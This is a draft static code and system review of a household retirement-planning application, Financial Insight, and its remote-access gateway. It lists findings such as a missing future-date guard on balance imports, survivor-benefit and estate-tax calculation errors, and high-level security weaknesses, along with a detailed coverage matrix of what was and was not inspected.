# System review — retirement planner, Financial Insight, remote usage, and all imports and exports

**Review date:** 2026-12-14 · **Depth:** deep · **Repository:** matthartzman/retirement_system · **Reviewed ref:** `claude/needs-action-flags` at `5f9d0cd23d74226e518982a2aa8f5896685267b7` (PR #595)

**ID prefix for this review: `R1214`.** Findings are written `R1214-<AREA>-<NN>` (areas ARC, FIN, UX, DOC, QA, and SEC for the security pass added after the panel). Work items are written `W<wave>-<NN>` inside this report and `R1214-W<wave>-<NN>` outside it.

**Status: draft, planner review applied.** The financial planner review returned **approved with changes**. The changes and their re-verification are recorded in section 14. That review is the financial-planner stage of this review. It does not replace the estate attorney, CPA or benefits review routed in W0-04, and it is not the human planner sign-off that golden re-pins need under FINANCIAL_METHODS D8.

---

## 1. Executive summary

**Assessment.** The system is large and mostly built with care. Every planner route must declare whether it can be used remotely and whether it writes, and remote access is refused unless a route is on the allow-list built from those declarations. Each remote user runs in their own worker process confined to their own workspace. Tax brackets, IRMAA surcharges and the federal estate exclusion are held as dated, sourced reference rows. Two exceptions are noted: household Medicare base premiums are plan rows with hard-coded defaults (FIN-04), and a blank estate exemption takes the latest row whatever the year (FIN-08). Earlier security waves fixed many issues, and the record of those fixes is easy to follow. After adversarial verification, no finding is critical or high. This review records **39 distinct material findings (19 medium, 20 low)**, and one more was merged as a duplicate. One of the low findings (R1214-FIN-09) was added at planner sign-off. A security pass run afterwards on remote access and all imports and exports added **13 more (1 medium, 12 low; R1214-SEC-01 to -13)**, for **52 material findings in all (20 medium, 32 low)**. None of this means the areas without findings are healthy: about a third of the coverage areas were inspected only in part (section 3 and section 12).

**Most important risks**

1. **Imported balances can be corrupted in the plan file (R1214-ARC-01).** The planner's Monarch balance import has no guard against future-dated rows. Financial Insight's own import has that guard. One future-dated row makes every real account look closed at $0. Automatic reconciliation can then write $0 into small accounts set to "Always update". In remote mode, the copy of balances kept by Financial Insight stops updating. The same importer also merges renamed accounts by deleting their history without first taking a copy.
2. **Some figures and guidance in the financial output are wrong.**
   - The survivor Social Security benefit is reduced twice when the deceased claimed early (R1214-FIN-03). The model also never lets a survivor take their own benefit first and switch to an unreduced survivor benefit later. That assumption goes to the benefits review (W0-04).
   - The federal "portability enabled" setting has no effect on the result (R1214-FIN-02). For a couple whose survivor estate is between about $15M and $30M, the model shows $0 of federal estate tax where up to about $6M is due without portability.
   - The default Medicare Part B premium is the 2025 figure, and the Part D and out-of-pocket fallbacks disagree with the schema (R1214-FIN-04).
   - The Charitable Giving sheet says qualified charitable distributions start only at the age required distributions begin, quotes the 2025 limit, and recommends a fixed year written for one household (R1214-FIN-06). The RMD Audit sheet uses member 1's RMD start age for both members (R1214-FIN-09).
   - A blank federal estate exemption takes next year's row as this year's base and indexes it again. This understates estate tax by up to about $384K for a couple at plan start (R1214-FIN-08). The defect is live from when next year's rows are added in late November until 31 December. It is live on the review date, clears on 2027-01-01, and comes back each year.
   - The Monte Carlo label "within 8 points of the exact engine" has not been tested on plans that are funded but at risk (R1214-FIN-01).
3. **Remote use is described as narrower than it is, and some of its controls are weaker than the records say.**
   - The README says the planner is never reachable from outside the home (R1214-DOC-01). With the multi-user server, each member uses a full planner over the internet.
   - The security model lists a CSV-write switch as fixed, but the switch can never be turned off (R1214-ARC-02).
   - Financial Insight's internet-facing listener on port 5058 does not reserve its port exclusively, unlike the gateway and the workers (R1214-ARC-03).
   - The new "Needs your action" list sends remote users to a page they are not allowed to open (R1214-UX-01).
   - The security pass found that Financial Insight's internet-facing 5058 listener lacks the gateway's protection against slow or oversized unauthenticated requests, so a stranger can make Financial Insight unresponsive for the owner and family (R1214-SEC-01, medium). Its sign-in throttling is account-wide and global, and its password re-checks are unlimited (R1214-SEC-02, -03). Local processes can forge the source address used for lockouts and audit (R1214-SEC-08).
   - Imported text (merchant names, notes, account names) reaches the workbook and CSV exports as live spreadsheet formulas and the offline HTML dashboard unescaped (R1214-SEC-09 to -11). Gateway backups contain sealed connector tokens that the security model says are excluded (R1214-SEC-13).
4. **Accessibility gaps in Financial Insight and the new nav flags.**
   - The account picker cannot practically be used with a keyboard (R1214-UX-04).
   - Explanatory text is below WCAG AA contrast (R1214-UX-05).
   - Dismissals fail without any message and move focus away from the list (R1214-UX-02).
   - The left-nav badges use overlapping words and are partly silent to screen readers (R1214-UX-06).

**Opportunities.** Several findings come from the same structural causes:

- the same logic kept in two places (two balance importers, two copies of the Draw Forecast limitation text);
- shims that always allow, which new code keeps building on;
- documentation statuses that nothing updates once work merges.

Fixing those causes would prevent whole groups of future defects.

**Planner verdict.** Approved with changes (section 14). Eight changes were requested, six of them material. On re-verification, four material changes were upheld and applied in full (PL-01, PL-02, PL-05, PL-06; PL-06 adds a new low finding). Two were partially upheld, and only their supported parts were applied (PL-03, PL-04). The two non-material wording changes were applied (PL-07, PL-08). No change was rejected. Dissent on FIN-01, FIN-03, FIN-02 and FIN-05 remains open (section 14).

**Top recommendations**

Section 15 holds an implementation plan covering these, all four risk categories above and the opportunities.

1. Build one shared guard for balance imports, used by both stores. It should reject dates after tomorrow, hold back partial renames instead of deleting history, and come with a plan-side purge and a test that both importers behave the same (W1-01, W1-02).
2. Fix the financial correctness defects. The survivor benefit formula, the estate exemption year, the Part B default and the Charitable Giving text need no outside sign-off to start. Re-pin the golden results once, in sequence, after planner sign-off (W1-03 to W1-07, W1-09). If the benefits review (W0-04) changes the survivor start-age assumption, a second re-pin is accepted for that change (W4-10). Show a notice that portability is always assumed until the estate attorney signs off (W1-05).
3. Correct the household README and the security records so they describe what remote access really exposes and how to respond to a lost phone. Decide whether the CSV-write switch should be removed or made real (W1-10, W1-11, W0-01, W2-02).
4. Reserve loopback ports exclusively for Financial Insight, the Admin app and the planner, and check who is listening before handing over a sign-in token (W2-01).
5. Stop labelling the Monte Carlo result "within 8 points" for any plan whose headline is under about 95% until the real fix is chosen (W1-08, then W0-03 and W4-07).
6. From the security pass: put Financial Insight's 5058 listener on the gateway's hardened server, then make its sign-in throttling per source once the forwarded address can be trusted (W2-11, then W2-12 to W2-14). Neutralise formulas and markup in every export (W2-16, W2-17), and correct the security model where it credits controls the code lacks (W1-13).

---

## 2. Scope and methodology

**Scope.** The retirement planner, Financial Insight, remote usage (the multi-user gateway, worker processes, the Financial Insight remote listener and the remote launchers), and all imports and exports. Imports cover Monarch balances, transactions and the connector, YTD transactions, broker activity, 1099-B, and holdings and plan CSVs. Exports cover the workbook, CSVs, plan files and backups.

**Date and depth.** 2026-12-14, deep.

**Roles.** Five experts worked in parallel: architect, financial planner, usability and accessibility, documentation, and quality. Each finding was then checked by an adversarial verifier. The orchestrator ran reconnaissance, deduplication, conflict resolution, synthesis, waves and validation; it is not a sixth expert. All five experts and all verifiers completed.

**Model tiers (capability alias → reasoning effort).** Expert reasoning: high (all five experts). Standard reasoning: medium. Reconnaissance: medium. Synthesis: high. Mechanical steps: low.

**Phases.**

1. Repository resolution and a read-only GitHub work-item inventory.
2. Reconnaissance and a shared system map and coverage matrix.
3. Five parallel expert reviews.
4. Adversarial verification of every finding.
5. Orchestrator synthesis (this draft).
6. Financial planner sign-off: approved with changes. Each material change was re-verified against the code, and the supported changes were applied (section 14).
7. Security pass, added after the report was written. Two security reviewers, one for remote access and one for all imports and exports, worked from this review's system map and findings and targeted the areas section 12 listed as not inspected. Each was followed by its own adversarial verifier. The pass was static and read-only, like the rest of the review. Its 13 findings (R1214-SEC-01 to -13) were merged into sections 1, 3, 4, 5, 9, 10, 12 and 13. They were not part of the planner sign-off, which they do not affect: none is a financial-rule finding.

**GitHub context.**

- Repository: matthartzman/retirement_system. Default branch: `main`.
- Reviewed ref: `claude/needs-action-flags` at `5f9d0cd2`, which is PR #595. PR #595 was merged during the review as `ac069c0f`. A local `git diff 5f9d0cd2..ac069c0f` is empty, so the reviewed code is the code on `main`.
- Issues: 0 open and 0 flagged or pending. The 5 closed issues fall under the explicit exclusion below.
- Releases: none. Tags: 3, all archive markers.
- Pending work is tracked in the repository in `documentation/reference/BACKLOG.md` and in plans under `documentation/future/`.
- 14 recent merged PRs were read or cross-checked by experts. 22 further relevant PRs were seen only as search titles.
- PR dispositions are listed in the last row of the coverage matrix and in section 13.

**Evidence rules.**

- Every finding cites files that its expert and its verifier opened.
- The orchestrator re-opened `src/server/attention_routes.py`, `src/monarch_balances_import.py:84-111` and `src/runtime_config.py`, and ran `git log` and `git diff`, to settle the duplicate and the conflicts.
- GitHub metadata is treated as context, not as proof of how the product behaves.

**Runtime validation.** None. This was a static, read-only review: nothing was built, no tests were run, and the application was not started. Runtime behavior was not validated during this review.

**Exclusion.** CI was intentionally excluded from this review.

---

## 3. Coverage matrix

A status of "inspected_no_material_finding" means no material defect was found in what was read. It does not mean the area is healthy. "partially_inspected", "not_inspected" and "could_not_validate" are coverage gaps. The full evidence lists are in `coverage.json`.

| Area | Status | Expert | Key evidence (first two of the full list) | Findings | Residual uncertainty |
|---|---|---|---|---|---|
| Architecture and module boundaries (engine, server, services, gateway, Financial Insight coupling) | finding_identified | architect | src/server/route_registry.py:1-151 — route()/RouteDeclaration — remote decision and write class are required per route; the registry is the single source for the allow-list and the gate; src/server/app_core.py:1179-1280 — _remote_mode_gate/_security_gate — worker token, then routing, then allow-list before any handler; CSRF/Origin gate; scrub after_request | R1214-ARC-01, R1214-ARC-02, R1214-ARC-08 | Engine internals (planning_engines, projection_stages) and the server_services layering were not reviewed in depth. FI's contract tests were not run. The 'two guarded importers' duplication (ARC-01) is the most consequential boundary problem found; others may exist in unread modules. GitHub: PR #595 (contextual_only for architecture; merged 2026-12-14 as ac069c0f, no diff from reviewed head 5f9d0cd2). |
| Compatibility layers and legacy migrations | finding_identified | architect | src/permissions.py:1-25 — LOCAL_PERMISSIONS — the permission shim always allows; src/runtime_config.py:88-168 — load_runtime_config — app_mode, allow_csv_write and identity are hardcoded (orchestrator re-read: allow_csv_write default True at line 59 and hardcoded True at line 148) | R1214-ARC-02, R1214-ARC-08 | legacy_store_migration.py, plan_data_migration.py and plan_data_backfill.py were not opened; migration correctness was not verified. |
| Configuration and settings precedence (app.db over plan rows, runtime config) | inspected_no_material_finding | architect | src/data_io.py:654-657 — parse_client._sv — app.db settings win over plan rows, then engine defaults; src/system_config.py:27-53,102-113 — SYSTEM_DEFAULTS/_effective — only runtime sections, plus Market Pricing, are always present in app.db | none | No material finding is not proof of health. Precedence is effectively install-wide only for Market Pricing, whose defaults always sit in app.db, so a plan's own Market Pricing rows are never read. The _sv comment conflicts with the engine_defaults docstring; the callers of the generic set_system_settings helper (app_core.py:280-282) were not all traced. |
| Dependencies and dependency declarations | finding_identified | architect | requirements.txt:1-27; pyproject.toml:55-67; requirements-gateway.txt:1-8 — the manifests disagree (segno, pypdf, requests); src/broker_1099b/pdf_text.py:1-30 — optional pypdf | R1214-ARC-04 | The frozen exe contents were not inspected. The Monarch Extractor's playwright dependency is in no tracked manifest (recon) and was not re-opened. |
| Persistence and storage (plan.rpx, app.db, identity.db, FI balance store, backups, snapshots) | finding_identified | architect | src/active_plan.py:244-300 — _PLAN_LOCK/edit_active_plan — single row-writer transaction; src/active_plan.py:639-649 — workspace_store — second write entry (used by attention, dismissals and the Monarch import) outside edit_active_plan | R1214-ARC-01, R1214-ARC-07 | identity.db, the gateway stores (store.py, share_store.py, backup_store.py, backup_crypto.py) and plan_db_replace were not opened. Concurrency between snapshot restore and in-flight edits was not analysed. GitHub: PR #495 (confirmed: F-03 held renames and pre-import snapshot exist only in FI's store); PR #492 (confirmed: F-02 future-date ceiling exists only in FI's store). |
| Performance and efficiency (build subprocess, Monte Carlo, frontend load, attention re-checks) | partially_inspected | architect | frontend/js/api_client.js:45 — refresh after every non-GET; frontend/js/dashboard_decomp_attention.js:39-77 — debounce and duplicate check on dismiss | none | Nothing was measured. The architect's coverage notes cite an attention re-check cost item (R1214-ARC-05), but it was not in the verified register passed to synthesis, so no performance finding is reported. The build subprocess, Monte Carlo (vectorized vs scalar) cost, frontend load (about 100 module scripts) and FI page-load cost were not inspected. GitHub: PR #595 (contextual_only). |
| Privacy and security (auth, sessions, permissions, data egress, exports, backups, secrets) | finding_identified | architect | src/http_runtime/server.py:72-80 — SO_REUSEADDR listener; financial_trends_reporter/main.py:534-590; admin_app/main.py:97-135 — port-in-use handoff | R1214-ARC-02, R1214-ARC-03, R1214-ARC-06 | Passkey/WebAuthn flows, gateway session/CSRF/TOTP code, backup encryption and DPAPI sealing, share snapshots and secret storage were not opened. Windows cross-account socket-sharing semantics (ARC-03) were not validated. Secret scanning of file contents was unavailable. GitHub: PR #495 (contextual_only); PR #492 (contextual_only); PR #590 (insufficient_evidence for architect: passkey code not opened; deferred set-up attempt limit confirmed by documentation expert, R1214-DOC-05). |
| Remote usage access control (route remote decisions, gateway, worker isolation, Admin app reach) | finding_identified | architect | src/server/remote_allowlist.py:1-50 — deny-by-default from the registry; src/server/app_core.py:1179-1199 — _remote_mode_gate | R1214-ARC-02, R1214-ARC-03, R1214-UX-01 | The gateway supervisor, ACL, fsguard and viewer/share routing were not opened. Remote-mode contract tests exist per docstrings but were not run. GitHub: PR #595 (confirmed: _skipped permission logic is dead); PR #590 (contextual_only); PR #586 (out_of_scope for architect); PR #556 (contextual_only); PR #492 (contextual_only). |
| Logging and observability (audit events, fallback log, run history) | inspected_no_material_finding | architect | src/fallback_log.py:1-33 — log_fallback — logs once per (site, exception type) per process; src/server/security_audit.py:111-126 — _audit — redacts and masks account numbers; swallows all exceptions silently | none | No material finding is not proof of health: audit failures are invisible and audit_events grows without bound; both judged low without growth data. FI trend-log integrity and gateway audit were not inspected. |
| Calculation engine (deterministic year loop, kernels, projection facade) | partially_inspected | financial_planner | src/projection_stages/deaths_and_spousal_rollover.py:46-113 — apply_deaths_and_filing_status — year of death stays MFJ; QSS window; Single the year after; src/projection_stages/roth_conversion_and_agi_tax.py:952-1035 — deduction stack and fed/state/IRMAA assembly | none | Withdrawal cascade modules, investment-tax/NIIT fixed point, home sale, rental, AMT/equity true-up and portfolio growth stages were not opened. Results depend on the calendar year (verified 2027 rows are ignored until 2027, except where a 'latest value' default is used, as in FIN-08; later years compound at brk_inf 2% default) — a reproducibility and assumption point, not a finding. |
| Monte Carlo assumptions and fidelity (vectorized default vs exact scalar) | finding_identified | financial_planner | src/planning_engines.py:3086-3133 — monte_carlo — vectorized is the default; src/planning_engines.py:2992-3014 — tolerance 8pp and per-policy label | R1214-FIN-01 | Vectorized projection internals, return/inflation path generators, mortality sampling and the 12% sigma default were not inspected. Whether any funded-but-at-risk household escapes the shortfall flag is unmeasured (needs a run). GitHub: BACKLOG QA-006 (in-repo, confirmed: open optimistic bias item). |
| Financial logic: withdrawals, account sequencing, depletion, owner draw policy | partially_inspected | financial_planner | src/owner_draw_policy.py:1-120 — priority_rank / rmd_pressure / early-59½ exposure / low_gain_first; src/taxes.py:484-487 — FIXED_WITHDRAWAL_CASCADE_DESCRIPTION — fixed order | R1214-DOC-11 | Withdrawal cascade stage modules, depletion/unfunded-gap handling and the HELOC last resort were not read line by line. No defect found in what was read; not proof the area is healthy. GitHub: PR #578 (contextual_only); PR #562 (contextual_only). |
| Tax workflows (brackets, LTCG, IRMAA, state tax, realized gains, Roth conversion, tax-law currency) | partially_inspected | financial_planner | src/tax_law.py:47-169 — dated lookup, MFJ fallback, IRMAA tier builder; reference_src/tax_law_v10.json — 2026 values spot-checked against reviewer knowledge (not primary sources): consistent | R1214-FIN-07, R1214-FIN-06 | 2027 rows post-date reviewer knowledge and were not verified. Roth optimizer, state income tax, AMT, QBI and NIIT fixed point not inspected. Open CPA question: senior deduction threshold for a qualifying surviving spouse (core.py:865-868). GitHub: PR #422 (insufficient_evidence: not read). |
| Retirement income and benefits workflows (Social Security, pensions, RMDs, annuities) | finding_identified | financial_planner | src/projection_stages/social_security_factors.py:8-107 — claim factors, spousal excess factor, survivor reduction; src/projection_stages/income.py:440-609 — own, spousal and survivor benefits | R1214-FIN-03, R1214-FIN-05 | Pension/annuity cash income, QLAC income, the SS earnings test and the SS funding cut were not inspected in detail. The forced survivor start at 60, the reduction locked for life, and the missing own-benefit-first switch to an unreduced survivor benefit are modelling assumptions routed to the W0-04 benefits review (FIN-03). |
| Healthcare and Medicare cost workflows | finding_identified | financial_planner | src/projection_stages/medicare_premiums.py:10-69 — proration, pre-65 bridge, premium sourcing; src/parsing/client_sections.py:436-450 — premium and ACA defaults | R1214-FIN-04 | ACA premium tax credit and LTC shock modeling were not inspected. The out-of-pocket cap mechanics were inspected (src/projection_stages/spending_and_rmd.py:679-712), but the adequacy of the $10,000 schema cap was not assessed. Planner assumption, not assessed: Part G / Medigap defaults to $0 in the parser and the schema (reference_src/schema.csv:325), linked to FINANCIAL_METHODS A20 and C8. ACA enhanced table rows are marked recalled/unverified in the dataset (A10). GitHub: PR #595 (contextual_only: yearly check covers tax-dashboard rows only). |
| Estate, survivor and beneficiary workflows (deaths, survivor household, DSUE, inherited accounts) | finding_identified | financial_planner | src/projection_stages/deaths_and_spousal_rollover.py:137-237 — spousal rollover and CST funding; src/after_tax.py:446-462,585-626,733-791 — heir 10-year rate, step-up regime, terminal estate tax | R1214-FIN-02, R1214-FIN-05, R1214-FIN-08 | Illinois and New York estate tax functions, gifting/lifetime exemption tracking, life insurance proceeds, QTIP and divorce/remarriage scenarios, apply_death_transition internals and beneficiary-designation audit were not read. FIN-08 is live only while the dataset holds a row dated after the current year (late November to 31 December each year); workbooks built in that window were not inventoried. |
| Financial Insight figures and planner consistency (live snapshot, projections, next draw, realized tax) | finding_identified | financial_planner | financial_trends_reporter/live_snapshot.py:983-1152 — _planner_tax reuses src.after_tax; financial_trends_reporter/realized_tax_line.py:35-75 — realized-gains tax line | R1214-FIN-07 | financial_trends_reporter/projections.py and the live-snapshot parse_client path were not opened, so stale-build vs live-plan divergence is not assessed. GitHub: PR #594 (contextual_only); PR #589 (contextual_only: next_draw logic inspected, no defect); PR #562 (contextual_only). |
| Draw Forecast and workbook financial content | finding_identified | financial_planner | src/draw_forecast.py:1-240 — engine-reconciled schedule, limitations L1-L5, YTD netting; src/draw_forecast_payload.py:228-316 — build_payload | R1214-FIN-06, R1214-FIN-01, R1214-DOC-11, R1214-FIN-09 | Workbook sheet 1H Draw Forecast writer, draw_timing.schedule_year and draw_asset_selection were not read. Other workbook sheets were sampled only. sheets_stress.py:1401 uses member 1's RMD age for both members' compliance column (raised at planner sign-off as R1214-FIN-09). Other sheets were not checked for the same pattern. GitHub: PR #578 (contextual_only for financial logic; confirmed duplicated L1-L5 text per documentation expert); PR #562 (contextual_only). |
| Planner UI and navigation (left nav, Plan Status, needs-your-action tags) | finding_identified | usability_accessibility | frontend/js/dashboard_decomp_attention.js:1-80 — atBadgeHtml/atItemHtml/loadAttention/attentionDismiss; frontend/js/dashboard_decomp_step_stats.js:290-360 — stepButton and group summary | R1214-UX-01, R1214-UX-02, R1214-UX-06 | Static only; nav tag fit and the Plan Status layout were not rendered. Most per-step page renderers were not inspected. GitHub: PR #595 (confirmed); PR #594 (contextual_only). |
| Financial Insight UI including phone layouts and sign-in screens | finding_identified | usability_accessibility | financial_trends_reporter/frontend/index.html:8-56,105-130,280,296-345,378-395 — styles; financial_trends_reporter/frontend/index.html:412-468 — body markup, landmarks, live regions, account dialog | R1214-UX-04, R1214-UX-05, R1214-UX-10, R1214-UX-07 | Inline script past line 1190, live_snapshot.js, realized.js, projections.js, totp/change_password/passkeys pages not read in full. Nothing rendered on a device. GitHub: PR #591 (contextual_only; More menu semantics in R1214-UX-10); PR #590 (contextual_only; sign-in reviewed, no UX finding); PR #589 (insufficient_evidence: not inspected). |
| Remote usage experience (sign-in, idle timeout, hidden controls, launchers) | finding_identified | usability_accessibility | frontend/js/remote_mode.js:1-126 — HIDE list, fetch wrapper, tick banner, activity events; src/gateway/store.py:40-59,920-955 — session limits | R1214-UX-01, R1214-UX-03, R1214-UX-09, R1214-UX-11, R1214-DOC-01 | Gateway enrol, account, sharing and viewer pages and the Admin app frontend were not read in depth. Changing what counts as session activity needs a security decision (W0-02). GitHub: PR #586 (contextual_only); PR #556 (contextual_only). |
| Accessibility (keyboard, focus, semantics, screen reader, contrast, text size) | finding_identified | usability_accessibility | frontend/index.html:12-25 — skip link, live regions, landmarks, text-size select, overlays; frontend/js/text_size.js:1-54 — text size and pref persistence | R1214-UX-02, R1214-UX-03, R1214-UX-04, R1214-UX-05, R1214-UX-06, R1214-UX-07, R1214-UX-10, R1214-UX-09 | No automated WCAG scanner or screen reader was run. Planner per-page form error association was not inspected. Accessibility test files exist but were not run and no outcome is claimed. |
| User-facing error handling and messages | finding_identified | usability_accessibility | frontend/js/api_client.js:22-53 — request error shape and attention refresh; frontend/js/action_dispatch.js:177-212 — async actions not awaited | R1214-UX-02, R1214-UX-08 | Non-exported actions and import-preview error paths (YTD, broker, 1099-B, holdings) were not traced end to end. GitHub: PR #595 (confirmed); PR #524 (contextual_only: dispatcher it introduced is a root cause in R1214-UX-02; PR not read). |
| Design and living documentation accuracy (DESIGN, FINANCIAL_METHODS, runbook, security model) | finding_identified | documentation | documentation/DESIGN.md:154-159,225-228 — 3.6 multi-user status and folder stale (DOC-02); documentation/DESIGN.md:1315-1326 vs src/attention.py:87-130 — 'failed or stalled imports' scope (DOC-05) | R1214-DOC-01, R1214-DOC-02, R1214-DOC-03, R1214-DOC-05, R1214-DOC-07, R1214-DOC-09, R1214-DOC-10, R1214-DOC-11, R1214-ARC-02 | DESIGN.md and OPERATIONS_RUNBOOK.md were read by section, not end to end. The documentation expert's coverage notes cite a DESIGN.md staleness item (R1214-DOC-06: STAGE_IMPLEMENTATIONS and deleted admin shell claims) that was not in the verified register passed to synthesis, so it is not reported as a finding. GitHub: PR #595 (confirmed); PR #590 (confirmed); PR #586 (contextual_only); PR #579 (confirmed); PR #578 (confirmed). |
| Generated references and document eligibility (API routes, feature catalog, index, status-uncertain docs) | finding_identified | documentation | documentation/reference/API_ROUTES.md:1-11,45-50 — planner-only scope; attention routes present; documentation/reference/FEATURE_CATALOG.md:1-10,63 — planner nav only | R1214-DOC-04, R1214-DOC-08 | 32 of 33 status-uncertain documents were not individually resolved and keep status-uncertain. The archive's 281 exclusions were not rechecked. SYSTEM_ARCHITECTURE_DIAGRAM.md was not inspected. Generators were not run. GitHub: PR #579 (confirmed); PR #391 (confirmed). |
| Tracked work and backlog context | finding_identified | documentation | documentation/reference/BACKLOG.md:1-41 — sole tracker; stale lot-growth row; no rows for PR deferrals; GitHub list_issues state=OPEN — 0 issues; list_pull_requests state=open — 0 (PR #595 merged as ac069c0f) | R1214-DOC-04, R1214-DOC-05 | Only PRs #590, #595, #578 and #562 were cross-checked for stated deferrals. 22 relevant PRs were seen as titles only; earlier merged PRs may hold further untracked deferrals. GitHub: PR #595 (confirmed); PR #594 (resolved: browser-only 'Ignore this time' gap closed by PR #595); PR #590 (confirmed); PR #578 (confirmed); PR #562 (contextual_only); PR #579 (confirmed). |
| Data integrity (missing, duplicate, stale values, ownership, units, rounding vs storage) | finding_identified | quality | src/monarch_balances_import.py:84-111 — import_balance_rows — stale guard only, no future-date guard (orchestrator re-read confirmed); src/stores/monarch_repo.py:149-178 — accounts_as_of — closed rule keyed on MAX(date) | R1214-ARC-01, R1214-QA-01, R1214-QA-03 | R1214-QA-01 is a duplicate of R1214-ARC-01. Ownership and household attribution of imported balances, and unit consistency across workbook sheets, were not traced. GitHub: PR #594 (contextual_only); PR #512 (contextual_only); PR #492 (confirmed via R1214-ARC-01). |
| Input validation | partially_inspected | quality | src/monarch_balances_import.py:31-56 — read_balances_csv — date not bounded; src/broker_activity/normalized.py:23-36 — number() accepts 'nan'/'inf' text without a finiteness check | R1214-ARC-01 | Fidelity/Vanguard parsers, 1099-B PDF parsing, holdings CSV and plan CSV validators not read line by line. Non-finite numbers in broker files were not traced to storage (possible gap, not raised). |
| Numeric precision and rounding (Decimal boundary, integer cents) | partially_inspected | quality | financial_trends_reporter/balance_store.py:97-111 — integer cents beside REAL in FI store; src/reconcile.py:91-92 — _money_text rounds to 2 decimals | none | Planner side stores floats; Decimal not used at import boundaries. Engine and workbook rounding not inspected. GitHub: PR #495 (contextual_only). |
| Dates and time handling (balance dates, tax years, year-end transition) | finding_identified | quality | src/monarch_balances_import.py:84-98 — stale-only guard; src/attention.py:67-84 — tax dismissal key includes the calendar year by design | R1214-ARC-01, R1214-QA-02 | Year-end rollover of YTD actuals, tax-year attribution of 1099-B sales across 31 December, and time-zone handling of the 04:00 job were not traced. GitHub: PR #492 (contextual_only). |
| Imports: CSV plan sets, holdings, YTD transactions | partially_inspected | quality | src/import_preview.py:71-180 — preview mirrors commit dedupe; 'non_current_year' always 0 (dead warning branch); src/ytd_tracking.py:527-600 — incremental dedupe merges duplicates within a file | R1214-QA-03 | src/csv_exchange/* (plan_csv, plan_set, rental_csv, core) were not read, so plan CSV round-trip fidelity is unverified. |
| Imports: broker activity and 1099-B | partially_inspected | quality | src/broker_activity/normalized.py:68-79 — assign_row_keys keeps identical fills and makes re-imports idempotent; src/broker_activity/etrade.py:57-125 — bond price rescale and redemption handling | R1214-ARC-04 | Fidelity and Vanguard parsers, 1099-B matching and wash-sale logic, and revert() were not read. No material defect in what was read, which does not establish correctness. |
| Imports: Monarch (extractor outbox, balances, upload, connector, reconciliation) | finding_identified | quality | src/monarch_balances_import.py:1-111 — guards: header, stale, 20% account drop; no future-date guard; src/monarch_upload.py:269-292 — shared path for the upload and connector | R1214-ARC-01, R1214-QA-01, R1214-DOC-09 | Extractor outbox (INSERT OR REPLACE, PR #512) and the transaction side of the connector were not opened. The Monarch Extractor scripts were read only for URL constants (DOC-09). GitHub: PR #594 (contextual_only); PR #512 (contextual_only). |
| Exports (workbook, dashboard HTML, CSV exports, plan files, share snapshots, backups) | partially_inspected | quality | src/server/sales_routes.py:415-426 — investment_income_csv — CSV export of user and broker text; no spreadsheet-formula neutralisation seen; src/csv_exchange/text_csv.py:38-46 — plain csv.writer | R1214-FIN-06, R1214-ARC-08 | Whether user or third-party text beginning with '=', '+', '-' or '@' reaches workbook or CSV exports (formula injection) was not traced end to end; recorded as an open question, not a finding. Backups, share snapshots, dashboard HTML and plan-file export were not inspected. GitHub: PR #578 (insufficient_evidence for quality: Draw Forecast sheet not inspected). |
| Testing (test inventory, golden masters, fixtures, coverage of scope) | finding_identified | quality | tests/test_attention_flags_functional.py:1-158 — 11 functional tests for PR #595; tests/test_trends_balance_future_date_regression.py:19-54 — FI-only F-02 regression | R1214-QA-02, R1214-ARC-01, R1214-FIN-01, R1214-FIN-02 | Golden-master fixtures and pin provenance were not opened. No tests were run, so nothing here says whether any test passes. GitHub: PR #595 (confirmed); PR #591 (out_of_scope for quality); PR #590 (out_of_scope for quality). |
| Needs-your-action flags and dismissals (PR #595, merged during the review) | finding_identified | quality | src/attention.py:1-181 — providers, check, carry_over, dismiss, restore; src/server/attention_routes.py:1-49 — REMOTE_OK GET, PLAN_WRITE dismiss, tax skipped without manage_clients (orchestrator re-read) | R1214-QA-02, R1214-UX-01, R1214-UX-02, R1214-UX-06, R1214-ARC-02, R1214-DOC-05 | Remote and view-only behaviour and the browser layout were not checked. tests/frontend/attention_flags.test.mjs was not opened. GitHub: PR #595 (confirmed: local main ac069c0f is the merge with no diff from the reviewed head). |
| Gateway internals, identity store, passkey sign-in, backups and share snapshots | partially_inspected | orchestrator | src/identity/store.py:28-29,123,376-382,428-430 — reset_totp leaves the password; check_current_password counts no failures (documentation expert, DOC-03/DOC-05); financial_trends_reporter/access_routes.py:513-525 — passkey_register_options (documentation expert); GitHub dispositions: PR #590 (confirmed for deferrals; passkey code not reviewed by the architect); PR #495 (contextual_only); PR #492 (contextual_only) | R1214-DOC-03, R1214-DOC-05, R1214-UX-03 | Not opened by any expert: gateway supervisor, ACL, fsguard, accounts, share_store, share snapshots, backup_store and backup_crypto (DPAPI sealing), identity.db schema, and the WebAuthn verification flow. These are in the remote-usage scope and are coverage gaps, not healthy areas. |
| Security pass: gateway sign-in, sessions, CSRF/Origin, cookies, lockout, TOTP, proxy and worker token handoff | finding_identified | security | src/gateway/app.py:1-794; src/gateway/store.py:340-1035; src/gateway/proxy.py:1-379; src/gateway/signin_throttle.py:1-83 | R1214-SEC-06, R1214-SEC-07, R1214-SEC-08 | Cookie flags, rotation, revocation, header stripping and the per-forward port-owner check were confirmed. Not opened: acl.py, key_acl.py, secret_box.py, ops.py, cli.py and the gateway HTML/JS pages. |
| Security pass: remote allow-list, shares, viewer gate, fsguard, backups, plan links, launcher mode | finding_identified | security | src/server/remote_allowlist.py:1-50; src/gateway/share_store.py:1-391; src/gateway/fsguard.py:1-184; src/gateway/plan_links.py:1-195 | R1214-SEC-04, R1214-SEC-05, R1214-SEC-13 | No cross-member access path was found in shares or the viewer gate. Hard-link cases, DACLs and Windows junction behaviour were not observed. share_publish.py and viewer_api.py were seen by grep only. |
| Security pass: identity store, Financial Insight remote sign-in and 5058 listener, passkeys | finding_identified | security | src/identity/store.py:20-40,300-640; financial_trends_reporter/access_routes.py:1-596; financial_trends_reporter/passkeys.py:1-152; src/http_runtime/server.py:1-99 | R1214-SEC-01, R1214-SEC-02, R1214-SEC-03, R1214-SEC-07 | WebAuthn verification is configured correctly (user verification required, single-use challenges, pinned origin). Whether the gateway and Financial Insight share one ts.net hostname was not established. |
| Security pass: imports (plan-set zip and CSV, plan file, broker activity, 1099-B, Monarch upload and connector) | finding_identified | security | src/csv_exchange/plan_set.py:88-108; src/broker_activity/normalized.py:1-101; src/monarch_connector.py:80-135,250-320; src/server/request_limits.py:1-70 | R1214-SEC-12 | No zip-slip, unsafe deserialization or shell use with imported values. 1099-B matching and wash sales, and the Monarch Extractor outbox, were not read. |
